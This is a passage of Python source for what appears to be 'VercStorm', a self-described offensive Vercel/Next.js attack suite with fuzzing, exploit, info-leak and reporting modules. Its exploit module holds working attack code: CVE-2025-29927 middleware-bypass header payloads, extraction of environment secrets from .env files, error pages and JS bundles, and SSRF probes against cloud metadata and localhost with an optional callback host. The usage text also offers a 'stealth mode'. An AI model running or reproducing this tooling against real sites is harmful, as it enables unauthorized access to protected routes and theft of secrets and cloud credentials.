                path, status, size = result
                found_paths.append((path, status, size))
                status_color = Fore.GREEN if status == 200 else Fore.YELLOW if status < 400 else Fore.RED
                print(f"{status_color}[{status}] {path} ({size} bytes){Style.RESET_ALL}")
        
        if found_paths:
            findings.append(Finding(
                title=f"Discovered {len(found_paths)} paths via fuzzing",
                severity="INFO",
                cve=None,
                target=base,
                description=f"Directory fuzzing discovered {len(found_paths)} accessible paths",
                evidence="\n".join([f"[{s}] {p}" for p, s, _ in found_paths]),
                remediation="Review discovered endpoints for sensitive functionality. "
                            "Ensure proper auth is enforced.",
                module="fuzzer"
            ))
        
        return findings
    
    async def param_fuzz(self, url: str, params: List[str] = None) -> List[Finding]:
        """Parameter fuzzing for hidden/alternative parameters."""
        base = url.rstrip("/")
        findings = []
        
        # Test common Vercel/Next.js parameters
        vercel_params = [
            ("__nextDataRequest", "1"),
            ("__nextDataRequest", "true"),
            ("__nextDataRequest", "data"),
            ("_rsc", "1"),
            ("_rsc", ""),
            ("__nextfallback", "true"),
            ("__nextfallback", ""),
            ("next", "1"),
            ("n", ""),
            ("slug", "admin"),
            ("preview", "true"),
            ("secret", "true"),
        ]
        
        async def check_param(param, value):
            test_url = f"{base}/?" if "?" not in base else f"{base}&"
            test_url += f"{param}={urllib.parse.quote(value)}"
            resp = await self.http.get(test_url)
            if resp and resp["status"] not in [404, 400]:
                # Compare with baseline
                baseline = await self.http.get(base)
                if baseline and len(resp["body"]) != len(baseline["body"]):
                    return (param, value, resp["status"], len(resp["body"]))
            return None
        
        print(f"{Fore.CYAN}[*] Parameter fuzzing...{Style.RESET_ALL}")
        
        batch_results = await asyncio.gather(*[check_param(p, v) for p, v in vercel_params],
                                              return_exceptions=True)
        
        found_params = []
        for result in batch_results:
            if result and isinstance(result, tuple):
                param, value, status, size = result
                found_params.append((param, value, status, size))
                print(f"{Fore.YELLOW}[+] Param: {param}={value} -> [{status}] ({size} bytes){Style.RESET_ALL}")
        
        if found_params:
            findings.append(Finding(
                title=f"Discovered {len(found_params)} sensitive parameters",
                severity="MEDIUM",
                cve=None,
                target=base,
                description="Parameter fuzzing revealed parameters that alter response behavior",
                evidence="\n".join([f"{p}={v} -> [{s}]" for p, v, s, _ in found_params]),
                remediation="Audit parameter handling. Ensure parameters don't bypass auth or reveal data.",
                module="fuzzer"
            ))
        
        return findings
    
    async def header_fuzz(self, url: str) -> List[Finding]:
        """Fuzz Vercel-specific bypass headers."""
        base = url.rstrip("/")
        findings = []
        
        bypass_values = [
            "1", "true", "bypass", "enabled", "admin",
            f"{base.split('//')[-1].split('.')[0]}",
            "development", "preview", "production",
            "supersecret", "bypass-token",
        ]
        
        async def check_bypass(header, value):
            test_headers = {header: value}
            resp = await self.http.get(base, headers=test_headers)
            if resp and resp["status"] == 200:
                # Check if response changes significantly
                baseline = await self.http.get(base)
                if baseline:
                    baseline_len = len(baseline["body"])
                    bypass_len = len(resp["body"])
                    diff = abs(baseline_len - bypass_len)
                    bypass_pct = diff / max(baseline_len, 1) * 100
                    
                    if bypass_pct > 30 or resp["status"] != baseline["status"]:
                        return (header, value, resp["status"], bypass_len, bypass_pct)
            return None
        
        print(f"{Fore.CYAN}[*] Header bypass fuzzing...{Style.RESET_ALL}")
        
        all_checks = [(h, v) for h in VERCEL_BYPASS_HEADERS for v in bypass_values]
        batch_results = await asyncio.gather(*[check_bypass(h, v) for h, v in all_checks],
                                              return_exceptions=True)
        
        bypasses_found = []
        for result in batch_results:
            if result and isinstance(result, tuple):
                header, value, status, size, pct = result
                bypasses_found.append((header, value, status, size, pct))
                print(f"{Fore.RED}[!] BYPASS: {header}: {value} -> [{status}] "
                      f"(diff: {pct:.1f}%){Style.RESET_ALL}")
        
        if bypasses_found:
            # Group by header for cleaner reporting
            headers_affected = list(set(h for h, _, _, _, _ in bypasses_found))
            findings.append(Finding(
                title=f"Vercel Protection Bypass via Header Manipulation",
                severity="CRITICAL",
                cve=None,
                target=base,
                description=f"Found {len(bypasses_found)} bypass header combinations "
                            f"affecting headers: {', '.join(headers_affected)}",
                evidence="\n".join([f"{h}: {v} -> [{s}] ({pct:.0f}% diff)" 
                                     for h, v, s, _, pct in bypasses_found]),
                remediation="Restrict Vercel protection bypass headers. Use Vercel Firewall "
                            "rules to block suspicious header combinations.",
                module="fuzzer"
            ))
        
        return findings
    
    async def run(self, url: str, wordlist: List[str] = None) -> List[Finding]:
        """Run all fuzzing modules."""
        print(f"{Fore.BLUE}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.BLUE}[FUZZ] Target: {url}{Style.RESET_ALL}")
        print(f"{Fore.BLUE}{'='*60}{Style.RESET_ALL}")
        
        findings = []
        
        # Default wordlist if none provided
        if not wordlist:
            wordlist = [
                "admin", "dashboard", "api", "config", "env", "debug",
                "test", "dev", "staging", "internal", "private", "secret",
                "backup", "log", "logs", "status", "health", "metrics",
                "swagger", "docs", "graphql", "webhook", "callback",
                "redirect", "proxy", "fetch", "static", "assets",
                ".well-known", "sitemap", "robots", "security",
                ".git", ".svn", "node_modules", "vendor",
            ]
        
        # Directory fuzzing
        dir_findings = await self.dir_fuzz(url, wordlist)
        findings.extend(dir_findings)
        
        # Parameter fuzzing
        param_findings = await self.param_fuzz(url)
        findings.extend(param_findings)
        
        # Header fuzzing
        header_findings = await self.header_fuzz(url)
        findings.extend(header_findings)
        
        return findings


# ═══════════════════════════════════════════════════════════════════
# MODULE 4: EXPLOIT
# ═══════════════════════════════════════════════════════════════════

class ExploitModule:
    """Active exploitation of confirmed vulnerabilities."""
    
    def __init__(self, http_client, verbose: bool = False):
        self.http = http_client
        self.verbose = verbose
        self.exploits_run = []
    
    async def exploit_middleware_bypass(self, url: str, target_path: str) -> Optional[Dict]:
        """CVE-2025-29927: Exploit middleware bypass to access protected resources."""
        base = url.rstrip("/")
        print(f"{Fore.RED}[EXPLOIT] Attempting CVE-2025-29927 bypass on {base}{target_path}{Style.RESET_ALL}")

        exploit_url = f"{base}{target_path}"
        payloads = [
            {"x-middleware-subrequest": "middleware"},
            {"x-middleware-subrequest": "pages/_middleware"},
            {"x-middleware-subrequest": "middleware,turbo"},
            {"x-middleware-subrequest": "true"},
            {"x-middleware-subrequest:": "middleware"},
        ]

        results = []
        success = False
        for headers in payloads:
            resp = await self.http.get(exploit_url, headers=headers)
            if resp:
                results.append({
                    "payload": headers,
                    "status": resp["status"],
                    "body_length": len(resp["body"]),
                    "body_preview": resp["body"][:200] if resp["status"] == 200 else "",
                })
                # Consider it a success if we get a 200 response (bypass worked)
                if resp["status"] == 200:
                    success = True

        return {
            "target": exploit_url,
            "technique": "x-middleware-subrequest header injection",
            "cve": "CVE-2025-29927",
            "results": results,
            "success": success
        }
    
    async def exploit_env_extraction(self, url: str) -> Optional[Dict]:
        """Attempt to extract environment variables via various techniques."""
        base = url.rstrip("/")
        print(f"{Fore.RED}[EXPLOIT] Attempting environment variable extraction{Style.RESET_ALL}")
        
        techniques = {}
        
        # Technique 1: Direct .env access
        for path in ["/.env", "/.env.local", "/.env.production", "/api/env"]:
            resp = await self.http.get(f"{base}{path}")
            if resp and resp["status"] == 200:
                env_vars = re.findall(r'([A-Z_]+)=(.+)', resp["body"])
                if env_vars:
                    techniques[f"direct_{path.replace('/','_')}"] = dict(env_vars)
        
        # Technique 2: Error-based extraction (trigger errors that leak env)
        error_triggers = [
            f"{base}/api/",
            f"{base}/_next/data/",
            f"{base}?__nextDataRequest=1",
        ]
        for trigger_url in error_triggers:
            resp = await self.http.get(trigger_url)
            if resp and resp["status"] in [500, 400]:
                body = resp["body"]
                leaked_vars = re.findall(r'(VERCEL_[A-Z_]+|NEXT_PUBLIC_[A-Z_]+|DATABASE_URL|JWT_SECRET)', body)
                if leaked_vars:
                    techniques["error_leak"] = list(set(leaked_vars))
        
        # Technique 3: JS bundle analysis (client-side secrets)
        resp = await self.http.get(base)
        if resp:
            js_urls = re.findall(r'src=["\'](/[^"\']*\.js(?:\.map)?)["\']', resp["body"])
            for js_path in js_urls[:10]:  # Limit to 10
                js_resp = await self.http.get(f"{base}{js_path}")
                if js_resp:
                    js_body = js_resp["body"]
                    leaked = re.findall(r'(NEXT_PUBLIC_[A-Z_]+)\s*[:=]\s*["\']([^"\']+)["\']', js_body)
                    if leaked:
                        techniques[f"js_leak_{js_path.split('/')[-1]}"] = dict(leaked)
        
        return {
            "target": base,
            "technique": "multi-vector env extraction",
            "extracted": techniques,
            "success": len(techniques) > 0
        }
    
    async def exploit_ssrf(self, url: str, callback_url: str = None) -> Optional[Dict]:
        """Exploit SSRF to probe internal services or exfiltrate data."""
        base = url.rstrip("/")
        print(f"{Fore.RED}[EXPLOIT] Attempting SSRF exploitation{Style.RESET_ALL}")
        
        targets = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/user-data/",
            "http://localhost:3000/api/",
            "http://127.0.0.1:8080/",
            "http://[::1]:3000/",
            "http://0.0.0.0:3000/",
        ]
        
        if callback_url:
            targets.append(callback_url)
        
        results = []
        for ssrf_target in targets:
            # Try via _next/image
            encoded = urllib.parse.quote(ssrf_target, safe='')
            test_urls = [
                f"{base}/_next/image?url={encoded}&w=64&q=1",
                f"{base}/api/fetch?url={encoded}",
                f"{base}/api/proxy?url={encoded}",
            ]
            
            for test_url in test_urls:
                resp = await self.http.get(test_url)
                if resp and resp["status"] not in [400, 403, 404]:
                    results.append({
                        "url": test_url,
                        "target": ssrf_target,
                        "status": resp["status"],
                        "response_snippet": resp["body"][:300],
                    })
        
        return {
            "target": base,
            "technique": "internal service probing via SSRF",
            "results": results,
            "success": len(results) > 0
        }
    
    async def run(self, url: str, exploit_type: str = "all", 
                  target_path: str = "/admin") -> List[Dict]:
        """Run exploit module."""
        print(f"{Fore.RED}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.RED}[EXPLOIT MODULE] Target: {url}{Style.RESET_ALL}")
        print(f"{Fore.RED}{'='*60}{Style.RESET_ALL}")
        
        results = []
        
        if exploit_type in ["all", "middleware_bypass"]:
            result = await self.exploit_middleware_bypass(url, target_path)
            results.append(("middleware_bypass", result))
        
        if exploit_type in ["all", "env_extraction"]:
            result = await self.exploit_env_extraction(url)
            results.append(("env_extraction", result))
        
        if exploit_type in ["all", "ssrf"]:
            result = await self.exploit_ssrf(url)
            results.append(("ssrf", result))
        
        for name, result in results:
            if result:
                print(f"{Fore.RED}[!] {name}: {'SUCCESS' if result.get('success', True) else 'FAILED'}{Style.RESET_ALL}")
                if self.verbose:
                    print(json.dumps(result, indent=2, default=str)[:1000])
            else:
                print(f"{Fore.YELLOW}[~] {name}: No exploit target identified{Style.RESET_ALL}")
        
        return results


# ═══════════════════════════════════════════════════════════════════
# MODULE 5: INFORMATION DISCLOSURE
# ═══════════════════════════════════════════════════════════════════

class InfoLeakModule:
    """Check for information disclosure vulnerabilities."""
    
    def __init__(self, http_client, verbose: bool = False):
        self.http = http_client
        self.verbose = verbose
    
    async def check_nextdata(self, url: str) -> Optional[Finding]:
        """Check __NEXT_DATA__ for sensitive information."""
        base = url.rstrip("/")
        resp = await self.http.get(base)
        if not resp:
            return None
        
        # Extract __NEXT_DATA__
        next_data_matches = re.findall(
            r'<script id="__NEXT_DATA__"[^>]*type="application/json"[^>]*>([^<]+)</script>',
            resp["body"]
        )
        
        if not next_data_matches:
            return None
        
        try:
            data = json.loads(next_data_matches[0])
            
            sensitive_fields = []
            
            # Check for exposed API keys / secrets
            for key in ["apiKey", "api_key", "secret", "token", "authToken",
                       "jwtSecret", "privateKey", "serviceRole"]:
                if key in str(data).lower():
                    sensitive_fields.append(key)
            
            # Check buildId
            build_id = data.get("buildId", "unknown")
            if build_id and build_id != "-":
                sensitive_fields.append(f"buildId: {build_id}")
            
            # Check page props
            props_str = json.dumps(data.get("props", {}))
            for pattern in r'(sk-[a-zA-Z0-9]{20,}|pk_[a-zA-Z0-9]{20,}|eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{10,})':
                matches = re.findall(pattern, props_str)
                if matches:
                    sensitive_fields.append(f"Potential token/key in props: {matches[0][:20]}...")
            
            if sensitive_fields:
                return Finding(
                    title="Sensitive Data in __NEXT_DATA__ JSON",
                    severity="HIGH",
                    cve=None,
                    target=base,
                    description=f"Found {len(sensitive_fields)} sensitive fields in __NEXT_DATA__",
                    evidence="\n".join(sensitive_fields[:10]),
                    remediation="Avoid exposing secrets in server-side props. "
                                "Use getServerSideProps carefully and sanitize serialized data.",
                    module="info_leak"
                )
            else:
                return Finding(
                    title="__NEXT_DATA__ Accessible (Route Map Exposed)",
                    severity="LOW",
                    cve=None,
                    target=base,
                    description="__NEXT_DATA__ script tag exposes route/page structure",
                    evidence=f"buildId: {build_id}\n"
                             f"Pages available: {list(data.get('props', {}).keys())[:5]}",
                    remediation="Review what's serialized in getServerSideProps. "
                                "Minimize data passed to client via props.",
                    module="info_leak"
                )
        except:
            return None
    
    async def check_vercel_json(self, url: str) -> Optional[Finding]:
        """Check for vercel.json or now.json exposed."""
        base = url.rstrip("/")
        
        for path in ["/vercel.json", "/now.json"]:
            resp = await self.http.get(f"{base}{path}")
            if resp and resp["status"] == 200:
                try:
                    config = json.loads(resp["body"])
                    sensitive_keys = []
                    
                    # Check for sensitive config
                    for key in ["buildCommand", "installCommand", "env", "secrets"]:
                        if key in config:
                            sensitive_keys.append(key)
                    
                    # Check for rewrites/redirects that could reveal internal routes
                    rewrites = config.get("rewrites", [])
                    redirects = config.get("redirects", [])
                    headers_config = config.get("headers", [])
                    
                    return Finding(
                        title="Vercel Configuration File Exposed",
                        severity="HIGH",
                        cve=None,
                        target=f"{base}{path}",
                        description=f"Vercel config file exposed at {path}. "
                                    f"Contains routing rules and potential secrets.",
                        evidence=json.dumps(config, indent=2)[:1000],
                        remediation="Prevent serving vercel.json/now.json in production. "
                                    "Use .vercelignore to exclude it from deployment.",
                        module="info_leak"
                    )
                except:
                    pass
        
        return None
    
    async def check_robots_sitemap(self, url: str) -> Optional[Finding]:
        """Check robots.txt and sitemap.xml for hidden paths."""
        base = url.rstrip("/")
        
        findings = []
        for path in ["/robots.txt", "/sitemap.xml"]:
            resp = await self.http.get(f"{base}{path}")
            if resp and resp["status"] == 200:
                disallowed = re.findall(r'Disallow:\s*(/\S+)', resp["body"])
                sitemaps = re.findall(r'Sitemap:\s*(\S+)', resp["body"])
                
                if disallowed or sitemaps:
                    findings.append(f"{path} reveals {len(disallowed)} disallowed paths, "
                                   f"{len(sitemaps)} sitemaps")
                    
                    if disallowed:
                        return Finding(
                            title="Robots.txt Discloses Hidden Paths",
                            severity="MEDIUM",
                            cve=None,
                            target=f"{base}{path}",
                            description=f"robots.txt exposes {len(disallowed)} disallowed paths "
                                        f"and {len(sitemaps)} sitemaps",
                            evidence=f"Disallowed: {disallowed[:10]}",
                            remediation="Use robots.txt only for crawl guidance, not security. "
                                        "Ensure disallowed paths are properly secured.",
                            module="info_leak"
                        )
        
        return None
    
    async def check_vercel_deployment_urls(self, domain: str) -> List[Finding]:
        """Search for preview/deployment URLs."""
        # This would use CT logs to find vercel.app subdomains
        # For now, we just note it as a technique
        findings = []
        return findings
    
    async def run(self, url: str, domain: str) -> List[Finding]:
        """Run all info disclosure checks."""
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[INFO LEAK] Target: {url}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*60}{Style.RESET_ALL}")
        
        findings = []
        
        tests = [
            ("__NEXT_DATA__ Analysis", self.check_nextdata(url)),
            ("vercel.json/now.json", self.check_vercel_json(url)),
            ("robots.txt/sitemap.xml", self.check_robots_sitemap(url)),
        ]
        
        results = await asyncio.gather(*[t[1] for t in tests], return_exceptions=True)
        
        for (name, _), result in zip(tests, results):
            if isinstance(result, Finding):
                findings.append(result)
                sev = result.severity
                print(f"{Fore.RED if sev in ['HIGH','CRITICAL'] else Fore.YELLOW}"
                      f"[!] {sev}: {result.title}{Style.RESET_ALL}")
            elif isinstance(result, Exception) and self.verbose:
                print(f"{Fore.YELLOW}[~] {name}: {result}{Style.RESET_ALL}")
            else:
                print(f"{Fore.GREEN}[✓] {name}: No disclosure found{Style.RESET_ALL}")
        
        return findings


# ═══════════════════════════════════════════════════════════════════
# MODULE 6: REPORTING
# ═══════════════════════════════════════════════════════════════════

class ReportModule:
    """Generate structured reports from findings."""
    
    @staticmethod
    def generate_summary(findings: List[Finding]) -> str:
        """Generate a text summary of all findings."""
        if not findings:
            return f"{Fore.GREEN}[✓] No vulnerabilities detected.{Style.RESET_ALL}"
        
        by_severity = OrderedDict()
        for level in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
            level_findings = [f for f in findings if f.severity.upper() == level]
            if level_findings:
                by_severity[level] = level_findings
        
        summary_parts = []
        summary_parts.append(f"\n{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
        summary_parts.append(f"{Fore.WHITE}📋 SCAN SUMMARY{Style.RESET_ALL}")
        summary_parts.append(f"{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
        
        for severity in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
            count = len([f for f in findings if f.severity.upper() == severity])
            if count > 0:
                if severity == "CRITICAL":
                    color = Fore.RED + Back.WHITE
                elif severity == "HIGH":
                    color = Fore.RED
                elif severity == "MEDIUM":
                    color = Fore.YELLOW
                elif severity == "LOW":
                    color = Fore.BLUE
                else:
                    color = Fore.WHITE
                summary_parts.append(f"  {color}{severity}: {count} finding(s){Style.RESET_ALL}")
        
        summary_parts.append(f"\n  Total Findings: {len(findings)}")
        summary_parts.append("")
        
        # Detailed findings
        for severity, sev_findings in by_severity.items():
            for f in sev_findings:
                sev_color = Fore.RED if severity in ["CRITICAL", "HIGH"] else Fore.YELLOW
                summary_parts.append(f"{sev_color}{'─'*60}{Style.RESET_ALL}")
                summary_parts.append(f"{sev_color}[{severity}]{Style.RESET_ALL} {f.title}")
                if f.cve:
                    summary_parts.append(f"  {Fore.CYAN}CVE:{Style.RESET_ALL} {f.cve}")
                summary_parts.append(f"  {Fore.CYAN}Target:{Style.RESET_ALL} {f.target}")
                summary_parts.append(f"  {Fore.CYAN}Description:{Style.RESET_ALL} {f.description}")
                summary_parts.append(f"  {Fore.CYAN}Remediation:{Style.RESET_ALL} {f.remediation}")
                summary_parts.append(f"  {Fore.CYAN}Evidence:{Style.RESET_ALL}")
                # Truncate evidence
                evidence_lines = f.evidence.split('\n')
                for line in evidence_lines[:5]:
                    summary_parts.append(f"    {line[:200]}")
                if len(evidence_lines) > 5:
                    summary_parts.append(f"    ... ({len(evidence_lines) - 5} more lines)")
                summary_parts.append("")
        
        return '\n'.join(summary_parts)
    
    @staticmethod
    def generate_json(findings: List[Finding]) -> str:
        """Generate JSON report."""
        return json.dumps([f.to_dict() for f in findings], indent=2)
    
    @staticmethod
    def generate_html(findings: List[Finding]) -> str:
        """Generate HTML report."""
        # Basic HTML template
        html_parts = ["""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>VercStorm Security Report</title>
    <style>
        body { font-family: -apple-system, system-ui, sans-serif; background: #0a0a0a; color: #e0e0e0; margin: 0; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        h1 { color: #ff4444; border-bottom: 2px solid #ff4444; padding-bottom: 10px; }
        h2 { margin-top: 30px; }
        .finding { background: #1a1a1a; border-radius: 8px; padding: 16px; margin: 10px 0; border-left: 4px solid #666; }
        .finding.CRITICAL { border-left-color: #ff0000; }
        .finding.HIGH { border-left-color: #ff4444; }
        .finding.MEDIUM { border-left-color: #ffaa00; }
        .finding.LOW { border-left-color: #4488ff; }
        .finding.INFO { border-left-color: #888888; }
        .title { font-size: 18px; font-weight: bold; }
        .cve { color: #ffaa00; font-size: 14px; }
        .severity { display: inline-block; padding: 2px 8px; border-radius: 4px; font-weight: bold; font-size: 12px; }
        .severity.CRITICAL { background: #ff0000; color: white; }
        .severity.HIGH { background: #ff4444; color: white; }
        .severity.MEDIUM { background: #ffaa00; color: black; }
        .severity.LOW { background: #4488ff; color: white; }
        .severity.INFO { background: #888888; color: white; }
        .field { margin: 8px 0; }
        .label { color: #888; font-size: 12px; text-transform: uppercase; }
        .value { margin-top: 2px; }
        pre { background: #111; padding: 10px; border-radius: 4px; overflow-x: auto; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>⚡ VercStorm Security Assessment Report</h1>
        <p>Generated: """ + datetime.datetime.now().isoformat() + """</p>
        <p>Total Findings: """ + str(len(findings)) + """</p>
"""]     
        # Summary counts
        for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
            count = sum(1 for f in findings if f.severity.upper() == sev)
            if count:
                html_parts.append(f'<p><span class="severity {sev}">{sev}</span>: {count}</p>')
        
        for f in findings:
            html_parts.append(f"""
        <div class="finding {f.severity.upper()}">
            <div><span class="severity {f.severity.upper()}">{f.severity}</span>
                  {' <span class="cve">' + f.cve + '</span>' if f.cve else ''}</div>
            <div class="title">{html.escape(f.title)}</div>
            <div class="field"><div class="label">Target</div><div class="value">{html.escape(f.target)}</div></div>
            <div class="field"><div class="label">Description</div><div class="value">{html.escape(f.description)}</div></div>
            <div class="field"><div class="label">Evidence</div><pre>{html.escape(f.evidence[:1000])}</pre></div>
            <div class="field"><div class="label">Remediation</div><div class="value">{html.escape(f.remediation)}</div></div>
            <div class="field"><div class="label">Module</div><div class="value">{html.escape(f.module)}</div></div>
        </div>""")
        
        html_parts.append("""    </div>
</body>
</html>""")
        
        return '\n'.join(html_parts)


# ═══════════════════════════════════════════════════════════════════
# MAIN ENGINE
# ═══════════════════════════════════════════════════════════════════

class VercStorm:
    """Main VercStorm engine orchestrating all modules."""
    
    def __init__(self, target: str, verbose: bool = False, threads: int = 50,
                 proxy: Optional[str] = None, delay: float = 0, output: str = "vercstorm_report"):
        self.target_domain = target.strip().lower()
        # Clean URL
        if not self.target_domain.startswith("http"):
            self.target_url = f"https://{self.target_domain}"
        else:
            self.target_url = self.target_domain
            self.target_domain = urllib.parse.urlparse(self.target_url).netloc
        
        self.verbose = verbose
        self.output = output
        self.findings = []
        self.http = HTTPClient(proxy=proxy, threads=threads, delay=delay, verbose=verbose)
        self.start_time = datetime.datetime.now()
    
    def print_header(self):
        print(BANNER)
        print(f"{Fore.WHITE}Target: {self.target_url}")
        print(f"Domain: {self.target_domain}")
        print(f"Threads: {self.http.threads}")
        if self.http.proxy:
            print(f"Proxy: {self.http.proxy}")
        print(f"Time: {self.start_time.isoformat()}")
        print(f"{Style.RESET_ALL}")
    
    async def run(self, modules: List[str] = None, 
                  exploit_type: str = "all",
                  target_path: str = "/admin") -> ScanResult:
        """Run selected modules against the target."""
        self.print_header()
        
        if modules is None:
            modules = ["recon", "scan", "fuzz", "exploit", "infoleak"]
        
        print(f"{Fore.WHITE}Active Modules: {', '.join(m.upper() for m in modules)}{Style.RESET_ALL}")
        print()
        
        async with self.http:
            result = ScanResult(target=ScanTarget(
                url=self.target_url,
                domain=self.target_domain
            ))
            
            # MODULE 1: Recon
            if "recon" in modules:
                recon = ReconModule(self.http, self.verbose)
                recon_results = await recon.run(self.target_domain)
                result.target.is_vercel = recon_results["is_vercel"]
                result.target.headers = recon_results.get("project_info", {}).get("headers", {})
                result.target.endpoints = [ep[0] for ep in recon_results.get("endpoints", [])]
                
                # Convert recon info to findings
                if recon_results["is_vercel"]:
                    result.add_finding(Finding(
                        title="Target Confirmed as Vercel-Hosted",
                        severity="INFO",
                        cve=None,
                        target=self.target_url,
                        description=f"Target is hosted on Vercel platform. "
                                   f"Project: {recon_results['project_info'].get('project', 'unknown')}",
                        evidence=f"Headers: {json.dumps(recon_results['project_info'].get('headers', {}), indent=2)}",
                        remediation="Standard Vercel testing applies.",
                        module="recon"
                    ))
                
                if recon_results["subdomains"]:
                    result.add_finding(Finding(
                        title=f"Subdomain Discovery ({len(recon_results['subdomains'])} found)",
                        severity="INFO",
                        cve=None,
                        target=self.target_domain,
                        description=f"CT log enumeration found {len(recon_results['subdomains'])} subdomains",
                        evidence="\n".join(list(recon_results["subdomains"])[:20]),
                        remediation="Review subdomains for staging/preview environments.",
                        module="recon"
                    ))
                
                if recon_results["endpoints"]:
                    ep_desc = "\n".join([f"[{s}] {p}" for p, s in recon_results["endpoints"]])
                    result.add_finding(Finding(
                        title=f"Endpoint Discovery ({len(recon_results['endpoints'])} found)",
                        severity="INFO",
                        cve=None,
                        target=self.target_url,
                        description=f"Discovered {len(recon_results['endpoints'])} accessible endpoints",
                        evidence=ep_desc,
                        remediation="Audit discovered endpoints for sensitivity.",
                        module="recon"
                    ))
            
            # MODULE 2: Vulnerability Scan
            if "scan" in modules:
                scanner = VulnScanner(self.http, self.verbose)
                vuln_findings = await scanner.run_all(self.target_url)
                for f in vuln_findings:
                    result.add_finding(f)
                self.findings.extend(vuln_findings)
            
            # MODULE 3: Fuzzer
            if "fuzz" in modules:
                fuzzer = FuzzerModule(self.http, self.verbose)
                fuzz_findings = await fuzzer.run(self.target_url)
                for f in fuzz_findings:
                    result.add_finding(f)
                self.findings.extend(fuzz_findings)
            
            # MODULE 4: Exploit
            if "exploit" in modules:
                exploit = ExploitModule(self.http, self.verbose)
                exploit_results = await exploit.run(self.target_url, exploit_type, target_path)
                for name, exp_result in exploit_results:
                    if exp_result and exp_result.get("success"):
                        result.add_finding(Finding(
                            title=f"Exploit Success: {name}",
                            severity="CRITICAL",
                            cve=exp_result.get("cve"),
                            target=self.target_url,
                            description=f"Exploit technique '{name}' succeeded against target",
                            evidence=json.dumps(exp_result, indent=2, default=str)[:1000],
                            remediation="Apply patches and mitigations immediately.",
                            module="exploit"
                        ))
            
            # MODULE 5: Info Leak
            if "infoleak" in modules:
                info_leak = InfoLeakModule(self.http, self.verbose)
                leak_findings = await info_leak.run(self.target_url, self.target_domain)
                for f in leak_findings:
                    result.add_finding(f)
                self.findings.extend(leak_findings)
            
            result.end_time = datetime.datetime.now().isoformat()
            
            # Generate report
            print(f"\n{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
            print(f"{Fore.WHITE}📊 GENERATING REPORT{Style.RESET_ALL}")
            print(f"{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
            
            summary = ReportModule.generate_summary(result.findings)
            print(summary)
            
            # Export reports
            json_report = ReportModule.generate_json(result.findings)
            html_report = ReportModule.generate_html(result.findings)
            
            # Write output files
            output_base = f"{self.output}_{self.target_domain}_{self.start_time.strftime('%Y%m%d_%H%M%S')}"
            
            with open(f"{output_base}.json", 'w') as f:
                f.write(json_report)
            print(f"{Fore.GREEN}[+] JSON report: {output_base}.json{Style.RESET_ALL}")
            
            with open(f"{output_base}.html", 'w') as f:
                f.write(html_report)
            print(f"{Fore.GREEN}[+] HTML report: {output_base}.html{Style.RESET_ALL}")
            
            # Summary text
            txt_path = f"{output_base}.txt"
            clean_summary = re.sub(r'\033\[[0-9;]*m', '', summary)
            with open(txt_path, 'w') as f:
                f.write(clean_summary)
            print(f"{Fore.GREEN}[+] Text report: {txt_path}{Style.RESET_ALL}")
            
            # CSV report
            csv_path = f"{output_base}.csv"
            with open(csv_path, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(["Severity", "CVE", "Title", "Target", "Description", "Remediation", "Module"])
                for finding in result.findings:
                    writer.writerow([
                        finding.severity, finding.cve or "", finding.title,
                        finding.target, finding.description, finding.remediation, finding.module
                    ])
            print(f"{Fore.GREEN}[+] CSV report: {csv_path}{Style.RESET_ALL}")
            
            # Print final score
            print(f"\n{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
            print(f"{Fore.WHITE}⚡ SCAN COMPLETE ⚡{Style.RESET_ALL}")
            critical = result.severity_count("CRITICAL")
            high = result.severity_count("HIGH")
            medium = result.severity_count("MEDIUM")
            low = result.severity_count("LOW")
            info = result.severity_count("INFO")
            print(f"  {Fore.RED}CRITICAL: {critical}{Style.RESET_ALL}")
            print(f"  {Fore.RED}HIGH:     {high}{Style.RESET_ALL}")
            print(f"  {Fore.YELLOW}MEDIUM:   {medium}{Style.RESET_ALL}")
            print(f"  {Fore.BLUE}LOW:      {low}{Style.RESET_ALL}")
            print(f"  {Fore.WHITE}INFO:     {info}{Style.RESET_ALL}")
            
            duration = datetime.datetime.now() - self.start_time
            print(f"\n  Duration: {duration}")
            print(f"{Fore.WHITE}{'='*60}{Style.RESET_ALL}")
            
            return result


# ═══════════════════════════════════════════════════════════════════
# CLI ENTRY POINT
# ═══════════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="VercStorm v2.0 — Offensive Vercel/Next.js Security Suite",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""\
            Examples:
              # Full scan (all modules)
              python vercstorm.py example.com
              
              # Scan with specific modules
              python vercstorm.py example.com --modules recon,scan
              
              # Scan with proxy and delays
              python vercstorm.py example.com --proxy http://127.0.0.1:8080 --delay 1
              
              # Exploit only
              python vercstorm.py example.com --modules exploit --exploit-type middleware_bypass
              
              # Stealth mode (low threads, high delay)
              python vercstorm.py example.com --threads 5 --delay 2 --verbose
        """)
    )
    
    parser.add_argument("target", help="Target domain or URL (e.g., example.com or https://example.com)")
    parser.add_argument("--modules", "-m", default="recon,scan,fuzz,exploit,infoleak",
                        help="Comma-separated modules: recon,scan,fuzz,exploit,infoleak (default: all)")
    parser.add_argument("--exploit-type", "-e", default="all",
                        choices=["all", "middleware_bypass", "env_extraction", "ssrf"],
                        help="Exploit type to run (default: all)")
    parser.add_argument("--target-path", "-p", default="/admin",
                        help="Target path for middleware bypass exploit (default: /admin)")
    parser.add_argument("--threads", "-t", type=int, default=50,
